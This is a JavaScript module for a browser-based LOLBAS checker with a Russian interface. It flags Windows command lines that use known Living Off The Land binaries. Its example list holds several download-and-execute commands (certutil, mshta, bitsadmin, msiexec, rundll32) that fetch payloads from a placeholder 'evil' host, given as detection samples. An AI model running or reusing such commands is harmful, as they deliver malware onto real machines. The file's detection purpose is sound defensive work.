// LOLBAS Checker — локальная проверка команд на Living Off The Land Binaries.
import { esc, el } from '/static/app.js';

const EXAMPLES = ['certutil -urlcache -split -f http://evil/x.exe x.exe', 'mshta http://evil/payload.hta', 'bitsadmin /transfer x http://evil/a.exe c:\\a.exe', 'msiexec /q /i http://evil/x.msi', 'rundll32 url.dll,OpenURL http://evil', 'ipconfig /all'];

export async function render(page) {
  page.appendChild(el(`<div class="card">
    <h2>LOLBAS Checker</h2>
    <p class="sub">Проверка Windows-командной строки на использование LOLBins (Living Off The Land Binaries) по базе <a href="https://lolbas-project.github.io" target="_blank" rel="noopener">LOLBAS Project</a>. Совпадения ищутся локально в браузере, команда никуда не отправляется.</p>
    <textarea id="cmdline" rows="3" placeholder="Вставьте командную строку для проверки…"></textarea>
    <div class="chip-row" id="examples"></div>
    <div id="status" class="empty-note">Загрузка базы LOLBAS…</div>
  </div>`));
  const resultBox = el('<div></div>');
  page.appendChild(resultBox);

  const input = page.querySelector('#cmdline');
  const status = page.querySelector('#status');
  const examplesBox = page.querySelector('#examples');
  examplesBox.appendChild(el('<span class="sub" style="align-self:center">Примеры:</span>'));
  for (const ex of EXAMPLES) {
    const chip = el(`<button type="button" class="ghost sm mono" style="font-size:10.5px">${esc(ex.split(' ')[0])}</button>`);
    chip.title = ex;
    chip.onclick = () => { input.value = ex; analyze(); };
    examplesBox.appendChild(chip);
  }

  let entries = [];
  let loadError = null;
  try {
    const resp = await fetch('/api/data/lolbas');
    const data = await resp.json();
    if (!resp.ok) throw new Error(data.error || 'Ошибка загрузки');
    entries = data.entries;
    status.textContent = `База загружена: ${entries.length} записей LOLBAS. Матчинг выполняется мгновенно и локально.`;
  } catch (err) {
    loadError = err;
    status.innerHTML = `<span style="color:var(--bad)">Не удалось загрузить базу LOLBAS: ${esc(err.message)}</span>`;
  }

  function analyze() {
    resultBox.innerHTML = '';
    if (loadError) return;
    const cmdline = input.value.trim();
    if (!cmdline) return;
    const lower = cmdline.toLowerCase();
    const tokens = lower.split(/[\s/\\|:;,=()"']+/).filter(Boolean);

    const hits = [];
    for (const entry of entries) {
      const exeName = entry.name.toLowerCase();
      // матч по имени бинарника как отдельному токену или в пути
      let matched = false;
      if (tokens.includes(exeName)) matched = true;
      else if (lower.includes('\\' + exeName) || lower.includes('/' + exeName)) matched = true;
      else {
        // матч по полному пути
        for (const p of entry.paths) {
          if (lower.includes(p.toLowerCase())) { matched = true; break; }
        }
      }
      // exeName без расширения тоже проверяем (rundll32 → rundll32.exe)
      if (!matched && exeName.includes('.')) {
        const bare = exeName.replace(/\.[^.]+$/, '');
        if (tokens.includes(bare) || lower.includes('\\' + bare + '.') || lower.includes('/' + bare + '.')) matched = true;
      }
      if (matched) hits.push(entry);
    }

    if (!hits.length) {
      resultBox.appendChild(el(`<div class="card"><span class="badge ok">LOLBins не обнаружены</span>
        <p class="sub" style="margin-top:6px">В командной строке не найдено известных бинарников/скриптов из базы LOLBAS. Это не гарантирует безопасность команды.</p></div>`));
      return;
    }

    resultBox.appendChild(el(`<div class="card" style="border-color:var(--warn)"><span class="badge warn">Найдено LOLBins: ${hits.length}</span>
      <p class="sub" style="margin-top:6px">Легитимные системные утилиты могут использоваться для выполнения вредоносных действий — проверьте контекст команды.</p></div>`));

    for (const hit of hits) {
      const commands = hit.commands.slice(0, 4).map((c) => `<div style="margin-top:8px">
        ${c.category ? `<span class="badge violet">${esc(c.category)}</span>` : ''}
        ${c.mitre_id ? `<span class="badge info">${esc(c.mitre_id)}</span>` : ''}
        <div class="mono" style="font-size:11.5px;margin-top:4px;word-break:break-all">${esc(c.command)}</div>
        <div class="detail" style="color:var(--muted);font-size:11.5px">${esc(c.description)}</div>
      </div>`).join('');
      resultBox.appendChild(el(`<div class="card">
        <div class="row" style="justify-content:space-between">
          <h2 style="margin:0" class="mono">${esc(hit.name)}</h2>
          <a class="badge info" href="${esc(hit.url)}" target="_blank" rel="noopener noreferrer">LOLBAS Project ↗</a>
        </div>
        <p class="sub" style="margin-top:6px">${esc(hit.description)}</p>
        ${hit.paths.length ? `<div class="sub" style="font-size:11px">Пути: <span class="mono">${esc(hit.paths.slice(0, 3).join(' · '))}</span></div>` : ''}
        ${commands}
      </div>`));
    }
  }

  input.oninput = analyze;
}
